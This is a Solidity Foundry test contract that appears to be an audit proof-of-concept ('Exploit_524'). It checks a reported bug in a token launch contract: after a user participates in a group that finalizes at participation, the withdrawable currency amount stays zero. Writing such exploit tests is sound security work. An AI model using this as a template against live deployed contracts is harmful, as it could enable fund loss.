// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L00_r5 is ExhibitHarness {
    function _setupFinalizeGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participateAsUser1() private returns (uint256 currencyAmount) {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        currencyAmount = _getCurrencyAmount(testLaunchGroupId, address(currency), request.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), currencyAmount);
        launch.participate(request, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _measureToken(address(currency));

        _setupFinalizeGroup();
        uint256 expected = _participateAsUser1();

        // Claimed harmful outcome: set() silently failed, so withdrawable amount stayed 0.
        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawable, 0, "withdrawable was actually updated, no silent failure");
        assertGt(expected, 0);
    }
}
